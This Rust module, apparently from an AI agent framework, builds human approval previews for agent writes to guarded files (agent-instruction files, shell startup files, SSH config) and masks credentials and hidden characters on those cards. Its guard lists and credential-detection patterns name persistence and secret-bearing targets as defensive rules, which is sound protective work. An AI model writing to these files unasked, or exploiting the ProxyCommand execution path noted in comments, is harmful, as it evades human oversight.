//! Approval preview for a write to a guarded file.
//!
//! A write through the file tools to a file that steers future agent behavior
//! (`AGENTS.md`, `SOUL.md`, and their kin) asks a person every single time.
//! The card shows the change itself: the operation and its target, then a
//! bounded excerpt of the unified diff against the current file (or of the new
//! content when the current file cannot be diffed), and beside the text a
//! structured [`ApprovalFileDiff`] that a client can draw.
//!
//! The invariants are load bearing:
//!
//! - Secrets are masked *before* the excerpt is cut, so a value sliced by the
//!   head/tail cut never loses the prefix or `KEY=` that identifies it.
//! - A diff is redacted one run of lines at a time with its markers removed,
//!   and a quoted secret phrase is masked whole.
//! - Only the region between the first and the last change is diffed, so a
//!   small edit in a very large file is still shown as a diff.
//! - A target the agent may not read (a guarded name linked to a credentials
//!   file, for instance) never shows its current content, and the current
//!   content of a file that has a second name is never read.
//! - A file holding a private key shows its masked new text instead of a diff,
//!   and a shell startup or SSH config file shows no neighbouring lines.

#![forbid(unsafe_code)]

use std::borrow::Cow;
use std::fmt::Write as _;
use std::io::Read as _;
use std::path::{Component, Path, PathBuf};
use std::sync::LazyLock;

use hermes_core::{HermesError, HermesHome, HermesResult, SecretScope};
use hermes_security::schedule_card::strip_terminal_escapes;
use hermes_security::{
    ApprovalFileDiff, OutboundSafetyPolicy, PathPolicy, Redactor, fnmatch_case, fold_file_name,
};
use regex::Regex;
use serde_json::{Value, json};

use crate::fs_tools::{
    anchor_requested_path, environment_path, file_safety_error, file_safety_policy_for,
    home_environment_path, parent_hermes_base_root,
};
use crate::memory_store::mask_credentials;
use crate::trait_def::{ApprovalGrantHandle, PreparedApproval, ToolContext};

/// Longest excerpt of the change shown as prompt text.
pub const PROTECTED_PREVIEW_MAX_CHARS: usize = 1_500;
/// Longest diff sent for a client to draw; a longer one keeps its head and tail.
pub const FILE_DIFF_MAX_CHARS: usize = 40_000;
/// Combined characters of current and proposed text that may still be diffed.
const PROTECTED_DIFF_MAX_CHARS: usize = 400_000;
/// Combined lines of current and proposed text that may still be diffed.
const PROTECTED_DIFF_MAX_LINES: usize = 4_000;
/// Unchanged lines drawn around each change.
pub const DIFF_CONTEXT_LINES: usize = 3;
/// Card kind of a guarded file write, whose body is a diff.
pub const FILE_WRITE_APPROVAL_KIND: &str = "file_write";
/// Approval key of a write to a protected agent-instruction file.
pub const PROTECTED_INSTRUCTION_PATTERN_KEY: &str = "protected_instruction_file";
/// Approval key of a write to the SSH client configuration.
pub const SSH_CONFIG_WRITE_PATTERN_KEY: &str = "ssh_config_write";
/// Approval key of a write to a login shell startup file.
pub const SHELL_RC_WRITE_PATTERN_KEY: &str = "shell_rc_write";
/// Armor marker of a PEM private key block.
const PRIVATE_KEY_MARKER: &str = "PRIVATE KEY-----";
/// Start of the placeholder that stands in for an extracted substitution.
const SUBSTITUTION_PREFIX: &str = "${HERMES_SUB_";
/// Largest current file read for a preview.
const MAX_CURRENT_TEXT_BYTES: u64 = 4 * 1024 * 1024;
/// Label of the payload when nothing more specific names it.
const DEFAULT_PAYLOAD_LABEL: &str = "full new content";

/// Basenames of the agent-instruction files the gate protects in any directory.
/// `hermes.md` and `.hermes.md` are the spellings the startup context and the
/// subdirectory loaders read, and `agents.override.md` overrides `AGENTS.md`.
const PROTECTED_INSTRUCTION_BASENAMES: &[&str] = &[
    "agents.md",
    "agents.override.md",
    "claude.md",
    "soul.md",
    ".cursorrules",
    ".hermes.md",
    "hermes.md",
];
/// Basenames of the login shell startup files.
const SHELL_STARTUP_BASENAMES: &[&str] = &[
    ".bashrc",
    ".zshrc",
    ".profile",
    ".bash_profile",
    ".zprofile",
];

/// A file whose write through the file tools always asks a person first.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum GuardedWrite {
    /// A file that steers future agent behavior.
    ProtectedInstruction,
    /// The SSH client configuration, which can steer execution.
    SshConfig,
    /// A login shell startup file, which runs its commands in every new shell.
    ShellStartup,
}

impl GuardedWrite {
    /// Approval key every write of this class is gated under.
    #[must_use]
    pub const fn pattern_key(self) -> &'static str {
        match self {
            Self::ProtectedInstruction => PROTECTED_INSTRUCTION_PATTERN_KEY,
            Self::SshConfig => SSH_CONFIG_WRITE_PATTERN_KEY,
            Self::ShellStartup => SHELL_RC_WRITE_PATTERN_KEY,
        }
    }

    /// Why a write of `target` needs a person's approval.
    #[must_use]
    pub fn description(self, target: &str) -> String {
        match self {
            Self::ProtectedInstruction => format!(
                "Write to protected agent-instruction file(s): {target}. These files steer \
                 future agent behavior; approval is always required (not bypassed by \
                 auto-approve)."
            ),
            Self::SshConfig => format!(
                "Write to SSH client config file(s): {target}. The SSH config can carry \
                 ProxyCommand / Match exec directives that run commands, so writes require \
                 your approval."
            ),
            Self::ShellStartup => format!(
                "Write to shell startup file(s): {target}. Shell startup files run their \
                 commands in every new login shell, so writes require your approval."
            ),
        }
    }
}

/// Which guarded class a write to `path` belongs to, if any.
///
/// Names are matched after Unicode normalization and case folding, so neither
/// a case variant nor a compatibility spelling of a protected name slips past.
/// `extra_patterns` are shell-style patterns matched against the leaf name. A
/// file directly inside a project-local `.hermes` directory steers behavior
/// too, unless that directory is one of `hermes_homes`, where the agent keeps
/// its own state. A `.mdc` rule is protected only directly inside Cursor's
/// instruction directory (`.cursor/rules`), the only place the loader reads it.
#[must_use]
pub fn classify_guarded_write(
    path: &Path,
    extra_patterns: &[&str],
    hermes_homes: &[PathBuf],
) -> Option<GuardedWrite> {
    let names: Vec<&str> = path
        .components()
        .filter_map(|component| match component {
            Component::Normal(name) => name.to_str(),
            _ => None,
        })
        .collect();
    let leaf = names.last().copied()?;
    let folded_leaf = fold_file_name(leaf);
    if PROTECTED_INSTRUCTION_BASENAMES.contains(&folded_leaf.as_str())
        || extra_patterns
            .iter()
            .any(|pattern| fnmatch_case(leaf, pattern) || fnmatch_case(&folded_leaf, pattern))
    {
        return Some(GuardedWrite::ProtectedInstruction);
    }
    let folded_parent = names
        .get(names.len().saturating_sub(2))
        .map(|parent| fold_file_name(parent));
    let folded_grandparent = names
        .get(names.len().saturating_sub(3))
        .map(|parent| fold_file_name(parent));
    if folded_parent.as_deref() == Some("rules")
        && folded_grandparent.as_deref() == Some(".cursor")
        && Path::new(&folded_leaf)
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("mdc"))
    {
        return Some(GuardedWrite::ProtectedInstruction);
    }
    if folded_parent.as_deref() == Some(".hermes")
        && !hermes_homes.iter().any(|home| path.starts_with(home))
    {
        return Some(GuardedWrite::ProtectedInstruction);
    }
    if SHELL_STARTUP_BASENAMES.contains(&folded_leaf.as_str()) {
        return Some(GuardedWrite::ShellStartup);
    }
    if folded_leaf == "config" && folded_parent.as_deref() == Some(".ssh") {
        return Some(GuardedWrite::SshConfig);
    }
    None
}

/// Whether `path` is a shell startup or SSH config file, whose neighbouring
/// lines can hold a password an edit never touched.
fn secret_neighbour_path(path: &Path, hermes_homes: &[PathBuf]) -> bool {
    matches!(
        classify_guarded_write(path, &[], hermes_homes),
        Some(GuardedWrite::SshConfig | GuardedWrite::ShellStartup)
    )
}

/// Unchanged lines shown around a change in `path`.
///
/// A shell startup or SSH config file shows none: a neighbouring line (an
/// `alias db='mysql -p...'`, for instance) can hold a password the edit never
/// touched.
#[must_use]
pub fn preview_context(path: &Path, hermes_homes: &[PathBuf]) -> usize {
    if secret_neighbour_path(path, hermes_homes) {
        0
    } else {
        DIFF_CONTEXT_LINES
    }
}

/// Whether a character renders as nothing on a card or reorders what is
/// drawn beside it.
fn is_hidden_display_char(character: char) -> bool {
    matches!(
        character,
        '\u{034f}'
            | '\u{061c}'
            | '\u{115f}'..='\u{1160}'
            | '\u{17b4}'..='\u{17b5}'
            | '\u{180b}'..='\u{180f}'
            | '\u{200b}'..='\u{200f}'
            | '\u{2028}'..='\u{202e}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{2800}'
            | '\u{3164}'
            | '\u{fe00}'..='\u{fe0f}'
            | '\u{feff}'
            | '\u{ffa0}'
            | '\u{e000}'..='\u{f8ff}'
            | '\u{e0000}'..='\u{e007f}'
            | '\u{e0100}'..='\u{e01ef}'
            | '\u{f0000}'..='\u{ffffd}'
            | '\u{100000}'..='\u{10fffd}'
    )
}

/// Make text drawn on an approval card safe to show.
///
/// Terminal escapes are stripped, a carriage return becomes a line break so
/// `\r` overwrite spoofing cannot hide content, every other control character
/// is dropped, and a character that renders as nothing or reorders what is
/// drawn beside it becomes a visible `\u{XXXX}` escape. The line feed of a
/// `\r\n` pair is the same break as its carriage return, not a second one.
#[must_use]
pub fn sanitize_display_text(text: &str) -> String {
    let stripped = strip_terminal_escapes(text);
    let mut clean = String::with_capacity(stripped.len());
    let mut after_carriage_return = false;
    for character in stripped.chars() {
        if after_carriage_return {
            after_carriage_return = false;
            if character == '\n' {
                continue;
            }
        }
        match character {
            '\n' | '\t' => clean.push(character),
            '\r' => {
                clean.push('\n');
                after_carriage_return = true;
            }
            _ if is_hidden_display_char(character) => {
                let _ = write!(clean, "\\u{{{:04x}}}", u32::from(character));
            }
            _ if character.is_control() => {}
            other => clean.push(other),
        }
    }
    clean
}

/// Mask secrets, then make the result safe to draw on a card.
fn redact_display(text: &str, secrets: Option<&SecretScope>) -> String {
    sanitize_display_text(&Redactor::redact_text(text, secrets))
}

/// `KEY="several words"`: a quoted value under a secret-named key is one
/// secret, so it is masked whole before the shared redactor sees it.
const QUOTED_VALUE_SPEC: &str = r#"(?:^|[^\w.-])(?P<lead>(?:export[ \t]+)?[\w.-]+["']?[ \t]*[=:][ \t]*)(?P<value>"(?:\\.|[^"\\\n])*"|'[^'\n]*')"#;

static QUOTED_VALUE: LazyLock<Option<Regex>> = LazyLock::new(|| Regex::new(QUOTED_VALUE_SPEC).ok());

/// Mask every quoted secret phrase in `text`, leaving all other text as it is.
fn mask_quoted_phrases(text: &str, secrets: Option<&SecretScope>) -> String {
    let Some(pattern) = QUOTED_VALUE.as_ref() else {
        return text.to_owned();
    };
    let mut masked = String::with_capacity(text.len());
    let mut cursor = 0_usize;
    for captures in pattern.captures_iter(text) {
        let Some(whole) = captures.get(0) else {
            continue;
        };
        let (Some(lead), Some(value)) = (captures.name("lead"), captures.name("value")) else {
            continue;
        };
        masked.push_str(text.get(cursor..whole.start()).unwrap_or(""));
        masked.push_str(&mask_quoted_phrase(
            whole.as_str(),
            lead.as_str(),
            value.as_str(),
            secrets,
        ));
        cursor = whole.end();
    }
    masked.push_str(text.get(cursor..).unwrap_or(""));
    masked
}

/// Mask one quoted phrase whole when the shared redactor would mask the same
/// key holding a single word.
///
/// A value that runs a command (`$(...)` or a backtick) is left alone: the
/// person approving must be able to see what it runs. The leading character
/// the match consumed to anchor the key is kept in front of the result.
fn mask_quoted_phrase(
    whole: &str,
    lead: &str,
    value: &str,
    secrets: Option<&SecretScope>,
) -> String {
    let words: Vec<&str> = value.split_whitespace().collect();
    let joined = format!("{lead}{}", words.concat());
    if words.len() < 2
        || value.contains("$(")
        || value.contains('`')
        || redact_display(&joined, secrets) == joined
    {
        return whole.to_owned();
    }
    let lead_start = whole.len().saturating_sub(lead.len() + value.len());
    let Some(anchor) = whole.get(..lead_start) else {
        return whole.to_owned();
    };
    format!("{anchor}{lead}*** ({} words hidden)", words.len())
}

/// Mask the secrets of text shown as it is (no diff markers to strip first).
fn redact_plain_text(text: &str, secrets: Option<&SecretScope>) -> String {
    redact_display(
        &mask_quoted_phrases(&sanitize_display_text(text), secrets),
        secrets,
    )
}

/// Display text of a shell command, tagged by whoever knows the action type.
///
/// Any copy that loses the tag is masked again as plain text. `masked` records
/// that `text` is already hidden, and `source` keeps the original when it was
/// masked without forcing so a surface that asks for `force` masks that once.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellCommand {
    /// Text shown to the approver.
    pub text: String,
    /// Whether `text` is already masked.
    pub masked: bool,
    /// Original text, when it was masked without `force`.
    pub source: Option<String>,
}

impl ShellCommand {
    /// Tag `text` as a shell command that has not been masked yet.
    #[must_use]
    pub fn new(text: impl Into<String>) -> Self {
        Self {
            text: text.into(),
            masked: false,
            source: None,
        }
    }

    /// The display text.
    #[must_use]
    pub fn as_str(&self) -> &str {
        &self.text
    }
}

impl std::fmt::Display for ShellCommand {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter.write_str(&self.text)
    }
}

#[derive(Debug, Clone)]
struct Substitution {
    placeholder: String,
    body: String,
    opener: &'static str,
    closer: char,
}

/// Mask a shell command for an approval card, or make any other text safe to draw.
///
/// Only a shell command is read as shell, and it is masked once. A secret token
/// is replaced while every sibling command and every command substitution stays
/// visible. `force` masks a text whose caller knows it is a command even when
/// the user turned shared redaction off.
#[must_use]
pub fn redact_approval_display(
    text: Option<&str>,
    force: bool,
    prose: bool,
    is_command: bool,
) -> String {
    let raw = text.unwrap_or_default();
    if is_command {
        sanitize_display_text(&mask_shell_command(raw, force, 0))
    } else {
        sanitize_display_text(&mask_plain_display(raw, prose))
    }
}

/// Mask one tagged shell command without masking an already-masked copy twice.
#[must_use]
pub fn redact_approval_shell_command(
    command: &ShellCommand,
    force: bool,
    prose: bool,
) -> ShellCommand {
    if command.masked {
        if !force {
            return command.clone();
        }
        if let Some(source) = command.source.as_deref() {
            let text = redact_approval_display(Some(source), true, prose, true);
            return ShellCommand {
                text,
                masked: true,
                source: None,
            };
        }
        return command.clone();
    }
    let source = command.text.clone();
    let text = redact_approval_display(Some(&source), force, prose, true);
    ShellCommand {
        text,
        masked: true,
        source: (!force).then_some(source),
    }
}

fn mask_plain_display(text: &str, _prose: bool) -> String {
    let redacted = Redactor::redact_text(text, None).replace("[REDACTED]", "***");
    mask_credentials(&redacted)
}

fn mask_shell_command(text: &str, _force: bool, depth: usize) -> String {
    if depth > 40 || text.len() > 200_000 || substitution_count(text) > 2_048 {
        return mask_plain_display(text, false);
    }
    let (template, substitutions) = extract_substitutions(text);
    let mut masked = String::with_capacity(template.len());
    for (start, end, separator_end) in shell_piece_ranges(&template) {
        let piece = template.get(start..end).unwrap_or_default();
        masked.push_str(&mask_shell_piece(piece, &substitutions, depth));
        masked.push_str(template.get(end..separator_end).unwrap_or_default());
    }
    masked
}

fn mask_shell_piece(piece: &str, substitutions: &[Substitution], depth: usize) -> String {
    let mut masked = piece.to_owned();
    if masked.contains("mount") {
        masked = mask_mount_options(&masked);
    }
    masked = mask_flag_values(&masked);
    masked = mask_header_values(&masked);
    masked = mask_shell_assignments(&masked, substitutions);
    masked = apply_preserving_substitutions(&masked, substitutions, redact_text_fragment);
    masked = apply_preserving_substitutions(&masked, substitutions, mask_credentials);
    restore_substitutions(&masked, piece, substitutions, depth)
}

/// Apply `apply` to every non-placeholder run so a URL or a placeholder never
/// disables the shared rules for the credentials beside it, and no rule ever
/// sees a placeholder it could rewrite only in part.
fn apply_preserving_substitutions(
    text: &str,
    substitutions: &[Substitution],
    apply: impl Fn(&str) -> String,
) -> String {
    let mut output = String::with_capacity(text.len());
    let mut cursor = 0_usize;
    while let Some((start, end)) = next_substitution_span(text, cursor, substitutions) {
        let fragment = text.get(cursor..start).unwrap_or_default();
        output.push_str(&apply(fragment));
        output.push_str(text.get(start..end).unwrap_or_default());
        cursor = end;
    }
    let tail = text.get(cursor..).unwrap_or_default();
    output.push_str(&apply(tail));
    output
}

fn next_substitution_span(
    text: &str,
    from: usize,
    substitutions: &[Substitution],
) -> Option<(usize, usize)> {
    substitutions
        .iter()
        .filter_map(|substitution| {
            let relative = text.get(from..)?.find(substitution.placeholder.as_str())?;
            let start = from + relative;
            Some((start, start + substitution.placeholder.len()))
        })
        .min()
}

fn redact_text_fragment(fragment: &str) -> String {
    Redactor::redact_text(fragment, None).replace("[REDACTED]", "***")
}

fn restore_substitutions(
    masked: &str,
    original: &str,
    substitutions: &[Substitution],
    depth: usize,
) -> String {
    let mut restored = masked.to_owned();
    for substitution in substitutions {
        let Some(position) = original.find(&substitution.placeholder) else {
            continue;
        };
        let secret = placeholder_is_secret(original, position);
        let body = if secret {
            mask_echo_literals(&mask_shell_command(
                &substitution.body,
                true,
                depth.saturating_add(1),
            ))
        } else {
            mask_shell_command(&substitution.body, true, depth.saturating_add(1))
        };
        let mut run = String::with_capacity(substitution.opener.len() + body.len() + 1);
        run.push_str(substitution.opener);
        run.push_str(&body);
        run.push(substitution.closer);
        restored = restored.replace(&substitution.placeholder, &run);
    }
    restored
}

fn substitution_count(text: &str) -> usize {
    text.match_indices("$(").count() + text.matches('`').count() / 2
}

fn substitution_prefix(text: &str) -> String {
    let mut generation = 0_usize;
    loop {
        let prefix = format!("{SUBSTITUTION_PREFIX}{generation}_");
        if !text.contains(&prefix) {
            return prefix;
        }
        generation = generation.saturating_add(1);
    }
}

fn extract_substitutions(text: &str) -> (String, Vec<Substitution>) {
    let mut template = String::with_capacity(text.len());
    let mut substitutions = Vec::new();
    let placeholder_prefix = substitution_prefix(text);
    let mut index = 0_usize;
    while index < text.len() {
        let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) else {
            break;
        };
        if character == '\\' {
            let end = index.saturating_add(1).saturating_add(
                text.get(index + 1..)
                    .and_then(|rest| rest.chars().next())
                    .map_or(0, char::len_utf8),
            );
            template.push_str(text.get(index..end).unwrap_or_default());
            index = end;
            continue;
        }
        if text.get(index..).is_some_and(|rest| rest.starts_with("$("))
            && let Some(end) = find_dollar_paren_end(text, index)
        {
            substitutions.push(Substitution {
                placeholder: format!("{placeholder_prefix}{}}}", substitutions.len()),
                body: text
                    .get(index + 2..end.saturating_sub(1))
                    .unwrap_or_default()
                    .to_owned(),
                opener: "$(",
                closer: ')',
            });
            if let Some(substitution) = substitutions.last() {
                template.push_str(&substitution.placeholder);
            }
            index = end;
            continue;
        }
        if character == '`'
            && let Some(end) = find_backtick_end(text, index)
        {
            substitutions.push(Substitution {
                placeholder: format!("{placeholder_prefix}{}}}", substitutions.len()),
                body: text.get(index + 1..end).unwrap_or_default().to_owned(),
                opener: "`",
                closer: '`',
            });
            if let Some(substitution) = substitutions.last() {
                template.push_str(&substitution.placeholder);
            }
            index = end + 1;
            continue;
        }
        template.push(character);
        index += character.len_utf8();
    }
    (template, substitutions)
}

fn find_dollar_paren_end(text: &str, start: usize) -> Option<usize> {
    let mut depth = 1_usize;
    let mut index = start + 2;
    let mut quote: Option<char> = None;
    while index < text.len() {
        let character = text.get(index..)?.chars().next()?;
        if character == '\\' {
            index = index.saturating_add(1).saturating_add(
                text.get(index + 1..)
                    .and_then(|rest| rest.chars().next())
                    .map_or(1, char::len_utf8),
            );
            continue;
        }
        match quote {
            Some(open) => {
                if character == open {
                    quote = None;
                }
            }
            None => {
                if matches!(character, '\'' | '"') {
                    quote = Some(character);
                } else if character == '(' {
                    depth = depth.saturating_add(1);
                } else if character == ')' {
                    depth = depth.saturating_sub(1);
                    if depth == 0 {
                        return Some(index + 1);
                    }
                }
            }
        }
        index += character.len_utf8();
    }
    None
}

fn find_backtick_end(text: &str, start: usize) -> Option<usize> {
    let mut index = start + 1;
    while index < text.len() {
        let character = text.get(index..)?.chars().next()?;
        if character == '\\' {
            index = escaped_end(text, index);
            continue;
        }
        if character == '`' {
            return Some(index);
        }
        index += character.len_utf8();
    }
    None
}

fn shell_piece_ranges(text: &str) -> Vec<(usize, usize, usize)> {
    let mut ranges = Vec::new();
    let mut start = 0_usize;
    let mut index = 0_usize;
    let mut quote: Option<char> = None;
    while index < text.len() {
        let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) else {
            break;
        };
        if character == '\\' {
            index = escaped_end(text, index);
            continue;
        }
        match quote {
            Some(open) => {
                if character == open {
                    quote = None;
                }
                index += character.len_utf8();
            }
            None => {
                if matches!(character, '\'' | '"') {
                    quote = Some(character);
                    index += character.len_utf8();
                } else if matches!(character, ';' | '|' | '&') {
                    let mut end = index + 1;
                    if matches!(character, '|' | '&')
                        && text
                            .get(end..)
                            .is_some_and(|rest| rest.starts_with(character))
                    {
                        end += 1;
                    }
                    ranges.push((start, index, end));
                    start = end;
                    index = end;
                } else if (character == '(' && group_starts_at(text, index))
                    || (character == ')' && group_ends_at(text, index))
                {
                    ranges.push((start, index, index + 1));
                    start = index + 1;
                    index += 1;
                } else {
                    index += character.len_utf8();
                }
            }
        }
    }
    ranges.push((start, text.len(), text.len()));
    ranges
}

fn group_starts_at(text: &str, index: usize) -> bool {
    text.get(..index)
        .and_then(|before| before.chars().next_back())
        .is_none_or(|previous| {
            previous.is_whitespace() || matches!(previous, ';' | '|' | '&' | '(')
        })
}

fn group_ends_at(text: &str, index: usize) -> bool {
    text.get(index + 1..)
        .and_then(|after| after.chars().next())
        .is_none_or(|next| {
            next.is_whitespace() || matches!(next, ';' | '|' | '&' | ')' | '<' | '>')
        })
}

fn mask_mount_options(text: &str) -> String {
    let mut output = String::with_capacity(text.len());
    let mut words = text.split_inclusive(char::is_whitespace);
    while let Some(word) = words.next() {
        let trimmed = word.trim_end();
        let suffix = &word[trimmed.len()..];
        if trimmed == "-o" {
            output.push_str(trimmed);
            output.push_str(suffix);
            if let Some(next) = words.next() {
                let next_trimmed = next.trim_end();
                let next_suffix = &next[next_trimmed.len()..];
                output.push_str(&mask_mount_list(next_trimmed));
                output.push_str(next_suffix);
            }
            continue;
        }
        if trimmed.contains("password=") || trimmed.contains("pass=") {
            output.push_str(&mask_mount_list(trimmed));
        } else {
            output.push_str(trimmed);
        }
        output.push_str(suffix);
    }
    output
}

fn mask_mount_list(text: &str) -> String {
    text.split(',')
        .map(|option| {
            let Some((name, value)) = option.split_once('=') else {
                return option.to_owned();
            };
            if matches!(
                name.trim().to_ascii_lowercase().as_str(),
                "password" | "pass" | "pw" | "credentials" | "credential"
            ) {
                let masked = mask_value_literals(value);
                format!("{name}={masked}")
            } else {
                option.to_owned()
            }
        })
        .collect::<Vec<_>>()
        .join(",")
}

fn mask_flag_values(text: &str) -> String {
    let lowered = text.to_ascii_lowercase();
    let docker_login = lowered.contains("docker login");
    let mut output = String::with_capacity(text.len());
    let mut words = text.split_inclusive(char::is_whitespace);
    while let Some(word) = words.next() {
        let trimmed = word.trim_end();
        let suffix = &word[trimmed.len()..];
        if let Some((flag, value)) = trimmed.split_once('=')
            && credential_flag(flag)
        {
            output.push_str(flag);
            output.push('=');
            output.push_str(&mask_value_literals(value));
            output.push_str(suffix);
            continue;
        }
        if credential_flag(trimmed) || (trimmed == "-p" && docker_login) {
            output.push_str(trimmed);
            output.push_str(suffix);
            if let Some(next) = words.next() {
                let next_trimmed = next.trim_end();
                let next_suffix = &next[next_trimmed.len()..];
                output.push_str(&mask_value_literals(next_trimmed));
                output.push_str(next_suffix);
            }
            continue;
        }
        output.push_str(trimmed);
        output.push_str(suffix);
    }
    output
}

fn credential_flag(flag: &str) -> bool {
    matches!(
        flag.to_ascii_lowercase().as_str(),
        "--password" | "--pass" | "--passwd" | "--token" | "--api-key" | "--secret" | "--key"
    )
}

fn closing_quote(text: &str, start: usize, quote: char) -> Option<usize> {
    let mut index = start;
    let mut escaped = false;
    while let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) {
        if escaped {
            escaped = false;
        } else if character == '\\' {
            escaped = true;
        } else if character == quote {
            return Some(index);
        }
        index += character.len_utf8();
    }
    None
}

fn mask_header_values(text: &str) -> String {
    let mut output = String::with_capacity(text.len());
    let mut cursor = 0_usize;
    let mut index = 0_usize;
    while index < text.len() {
        let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) else {
            break;
        };
        if matches!(character, '"' | '\'') {
            let Some(close) = closing_quote(text, index + character.len_utf8(), character) else {
                break;
            };
            let inside = text
                .get(index + character.len_utf8()..close)
                .unwrap_or_default();
            let Some(colon) = inside.find(':') else {
                index = close + character.len_utf8();
                continue;
            };
            let label = header_label(&inside[..colon]);
            if sensitive_header(&label) {
                let raw_value = inside.get(colon + 1..).unwrap_or_default();
                let leading = raw_value.len() - raw_value.trim_start().len();
                let trailing = raw_value.len() - raw_value.trim_end().len();
                let value = raw_value.trim();
                if !value.is_empty() {
                    output.push_str(text.get(cursor..index).unwrap_or_default());
                    output.push(character);
                    output.push_str(inside.get(..colon + 1).unwrap_or_default());
                    output.push_str(raw_value.get(..leading).unwrap_or_default());
                    if value.contains(SUBSTITUTION_PREFIX) {
                        output.push_str(&mask_value_literals(value));
                    } else {
                        output.push_str("***");
                    }
                    output.push_str(
                        raw_value
                            .get(raw_value.len().saturating_sub(trailing)..)
                            .unwrap_or_default(),
                    );
                    cursor = close;
                }
            }
            index = close + character.len_utf8();
            continue;
        }
        index += character.len_utf8();
    }
    output.push_str(text.get(cursor..).unwrap_or_default());
    output
}

fn header_label(prefix: &str) -> String {
    prefix
        .trim()
        .trim_matches(|character: char| character == '"' || character == '\'')
        .rsplit([' ', '-', '_'])
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase()
}

fn sensitive_header(label: &str) -> bool {
    [
        "password",
        "passwd",
        "pass",
        "token",
        "secret",
        "key",
        "authorization",
        "credential",
        "cookie",
        "session",
    ]
    .iter()
    .any(|needle| label == *needle || label.contains(needle))
}

fn mask_shell_assignments(text: &str, substitutions: &[Substitution]) -> String {
    if substitutions.is_empty() {
        return text.to_owned();
    }
    let mut output = String::with_capacity(text.len());
    let mut cursor = 0_usize;
    let mut index = 0_usize;
    while index < text.len() {
        let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) else {
            break;
        };
        if character == '='
            && let Some((_key_start, key)) = assignment_key_before(text, index)
            && credential_like_key(&key)
        {
            let value_start = index + 1;
            let value_end = value_end_after(text, value_start);
            let value = text.get(value_start..value_end).unwrap_or_default();
            if value.contains(SUBSTITUTION_PREFIX) {
                output.push_str(text.get(cursor..value_start).unwrap_or_default());
                output.push_str(&mask_value_literals(value));
                cursor = value_end;
            }
            index = value_end.max(index + 1);
            continue;
        }
        index += character.len_utf8();
    }
    output.push_str(text.get(cursor..).unwrap_or_default());
    output
}

fn assignment_key_before(text: &str, equals: usize) -> Option<(usize, String)> {
    let before = text.get(..equals)?;
    let key_end = before.trim_end().len();
    let key_start = before
        .get(..key_end)?
        .rfind(|character: char| {
            character.is_whitespace()
                || matches!(character, ';' | '&' | '|' | '"' | '\'' | '(' | ')')
        })
        .map_or(0, |offset| offset + 1);
    let key = before.get(key_start..key_end)?.trim();
    if key.is_empty()
        || !key
            .chars()
            .all(|character| character.is_ascii_alphanumeric() || matches!(character, '_' | '-'))
    {
        return None;
    }
    Some((key_start, key.to_owned()))
}

fn value_end_after(text: &str, start: usize) -> usize {
    let mut end = start;
    while let Some(character) = text.get(end..).and_then(|rest| rest.chars().next()) {
        if character.is_whitespace()
            || matches!(character, ';' | '&' | '|' | ')' | ',' | '"' | '\'')
        {
            break;
        }
        end += character.len_utf8();
    }
    end
}

fn credential_like_key(key: &str) -> bool {
    let lowered = key.to_ascii_lowercase();
    [
        "password",
        "passwd",
        "pwd",
        "secret",
        "token",
        "apikey",
        "key",
        "credential",
        "auth",
    ]
    .iter()
    .any(|needle| lowered == *needle || lowered.contains(needle))
        && !lowered.ends_with("_file")
        && !lowered.ends_with("_path")
        && !lowered.ends_with("_url")
}

fn placeholder_is_secret(text: &str, position: usize) -> bool {
    let assignment_end = if position > 0 && text.as_bytes().get(position - 1) == Some(&b'=') {
        position - 1
    } else {
        position
    };
    if let Some((_start, key)) = assignment_key_before(text, assignment_end)
        && credential_like_key(&key)
    {
        return true;
    }
    let before = text.get(..position).unwrap_or_default();
    if let Some(label_text) = before.trim_end().strip_suffix(':') {
        let label = header_label(label_text);
        if sensitive_header(&label) || matches!(label.as_str(), "user" | "basic" | "login") {
            return true;
        }
    }
    let token_start = text
        .get(..position)
        .and_then(|before| {
            before.rfind(|character: char| {
                character.is_whitespace() || matches!(character, '"' | '\'' | ';' | '&' | '|')
            })
        })
        .map_or(0, |offset| offset + 1);
    let token_end = text
        .get(position..)
        .and_then(|after| after.find(char::is_whitespace))
        .map_or(text.len(), |offset| position + offset);
    let token = text.get(token_start..token_end).unwrap_or_default();
    let relative = position.saturating_sub(token_start);
    let prefix = token.get(..relative).unwrap_or_default();
    if let Some(colon) = prefix.rfind(':') {
        let label = header_label(prefix.get(..colon).unwrap_or_default());
        if sensitive_header(&label) || matches!(label.as_str(), "user" | "basic" | "login") {
            return true;
        }
    }
    if let Some(word) = text
        .get(..token_start)
        .and_then(|before| before.split_whitespace().next_back())
        && (credential_flag(word) || word == "-p")
    {
        return true;
    }
    token.contains("://") && token.find('@').is_some_and(|at| relative < at)
}

fn mask_value_literals(value: &str) -> String {
    let parts = literal_parts(value);
    if parts.is_empty() {
        return value.to_owned();
    }
    let mut output = String::with_capacity(value.len());
    let mut cursor = 0_usize;
    for (start, end) in parts {
        output.push_str(value.get(cursor..start).unwrap_or_default());
        output.push_str("***");
        cursor = end;
    }
    output.push_str(value.get(cursor..).unwrap_or_default());
    output
}

fn literal_parts(value: &str) -> Vec<(usize, usize)> {
    let mut parts = Vec::new();
    let mut literal_start: Option<usize> = None;
    let mut index = 0_usize;
    while index < value.len() {
        let Some(character) = value.get(index..).and_then(|rest| rest.chars().next()) else {
            break;
        };
        let skip_end = if character == '$' {
            reference_end(value, index)
        } else if character == '`' {
            find_backtick_end(value, index).map(|end| end + 1)
        } else {
            None
        };
        if let Some(skip_end) = skip_end {
            if let Some(start) = literal_start.take()
                && start < index
            {
                parts.push((start, index));
            }
            index = skip_end;
            continue;
        }
        if character == '*'
            && value
                .get(index..)
                .is_some_and(|rest| rest.starts_with("***"))
        {
            if let Some(start) = literal_start.take()
                && start < index
            {
                parts.push((start, index));
            }
            index += 3;
            continue;
        }
        literal_start.get_or_insert(index);
        index += character.len_utf8();
    }
    if let Some(start) = literal_start
        && start < value.len()
    {
        parts.push((start, value.len()));
    }
    parts
}

